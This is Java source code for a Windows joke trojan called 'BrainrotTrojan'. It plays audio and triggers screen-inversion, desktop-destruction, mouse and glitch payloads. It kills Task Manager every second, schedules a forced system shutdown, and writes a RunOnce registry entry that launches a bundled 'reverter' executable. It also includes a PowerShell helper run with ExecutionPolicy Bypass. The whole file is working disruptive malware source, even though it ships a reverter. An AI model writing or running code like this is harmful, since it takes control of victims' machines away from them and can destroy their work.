
import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.nio.file.*;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;

import javax.sound.sampled.AudioInputStream;
import javax.sound.sampled.AudioSystem;
import javax.sound.sampled.Clip;
import javax.swing.JFrame;

import com.sun.jna.platform.win32.Advapi32Util;
import com.sun.jna.platform.win32.WinReg;

public class Main {
	
	public static Path logPath;
	
	public static void main(String[] args) throws Exception {
		System.setProperty("sun.java2d.d3d", "false");

		// create appdata folder
		Path folder = Paths.get(System.getenv("APPDATA"), "BrainrotTrojan");
		Files.createDirectories(folder);
		logPath = folder.resolve("log.txt");
		
		Files.deleteIfExists(logPath);
		
		// extract reverter to startup
		InputStream in = Main.class.getResourceAsStream("/BrainrotTrojanReverter.exe");
		File currentLocation = new File(Main.class.getProtectionDomain().getCodeSource().getLocation().toURI());
		Path programDir = currentLocation.isDirectory() ? currentLocation.toPath() : currentLocation.getParentFile().toPath();
		Path reverterpath = programDir.resolve("BrainrotTrojanReverter.exe");
		Files.copy(in, reverterpath, StandardCopyOption.REPLACE_EXISTING);
		
		Advapi32Util.registrySetStringValue(
			    WinReg.HKEY_CURRENT_USER,
			    "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
			    "BrainrotTrojanReverter",
			    "\"" + reverterpath.toAbsolutePath() + "\""
			);
		
		AudioInputStream audio = AudioSystem.getAudioInputStream(Main.class.getResource("/alerta.wav"));
		
		System.out.println(Main.class.getResource("/alerta.wav"));
		Clip clip = AudioSystem.getClip();
		clip.open(audio);
		clip.start();
		
		TaskManagerKiller();
		
		Payloads.EarlyScreenInvert();
		Thread.sleep(12000);
		Payloads.DestroyDesktop();
		Payloads.SearchTimer();
		Thread.sleep(3500);
		Payloads.IconGenerator();
		Payloads.BrainrotBomb();
		try {
			@SuppressWarnings("unused")
			Process process = Runtime.getRuntime().exec(new String[] { "cmd.exe", "/c", "start", "shutdown", "/s", "/f", "/t", "120" } );
		} catch (IOException e1) {
			e1.printStackTrace();
		}
		Payloads.ESIScheduler.shutdownNow();
		Thread.sleep(10000);
		Payloads.SixSevenExplosion();
		Payloads.CrazyMouse();
		Thread.sleep(20000);
		Payloads.ScreenGlitches();
		Thread.sleep(30000);
		Payloads.GlitchesPhase2 = true;
		Thread.sleep(3000);
		try {
			@SuppressWarnings("unused")
			Process process = Runtime.getRuntime().exec(new String[] { "cmd.exe", "/c", "start", "shutdown", "-a" } );
		} catch (IOException e1) {
			e1.printStackTrace();
		}
		
		try {
			@SuppressWarnings("unused")
			Process process = Runtime.getRuntime().exec(new String[] { "cmd.exe", "/c", "start", "start", "BrainrotTrojanReverter.exe" } );
		} catch (IOException e1) {
			e1.printStackTrace();
		}
		System.exit(0);
		
//		JFrame exitWindow = new JFrame();
//		exitWindow.setSize(100, 100);
//		exitWindow.setDefaultCloseOperation(JFrame.EXIT_ON_CLOSE);
//		exitWindow.setVisible(true);
		
	}
	
	// entirely AI generated code lol
	// i was sick and without patience
	public static void criarAtalhoWindows(String caminhoTarget, String caminhoAtalho) {
        String scriptPowerShell = String.format(
            "$WshShell = New-Object -ComObject WScript.Shell; " +
            "$Shortcut = $WshShell.CreateShortcut('%s'); " +
            "$Shortcut.TargetPath = '%s'; " +
            "$Shortcut.Save()", 
            caminhoAtalho, caminhoTarget
        );

        ProcessBuilder processBuilder = new ProcessBuilder(
            "powershell.exe", 
            "-ExecutionPolicy", "Bypass", 
            "-Command", scriptPowerShell
        );

        try {
            Process process = processBuilder.start();
            int exitCode = process.waitFor();
            
            if (exitCode == 0) {
                System.out.println("Atalho criado com sucesso!");
            } else {
                System.err.println("Erro ao criar o atalho. Código de saída: " + exitCode);
            }
        } catch (IOException | InterruptedException e) {
            e.printStackTrace();
        }
    }
	
	public static void TaskManagerKiller() {
		ScheduledExecutorService taskMgrScheduler = Executors.newScheduledThreadPool(1);
		taskMgrScheduler.scheduleAtFixedRate(() -> {
			ProcessBuilder p = new ProcessBuilder("cmd.exe", "/c", "taskkill", "/f", "/im", "taskmgr.exe");
			try {
				p.start();
			} catch (IOException e) {
				e.printStackTrace();
			}
		}, 0, 1, TimeUnit.SECONDS);
	}
}
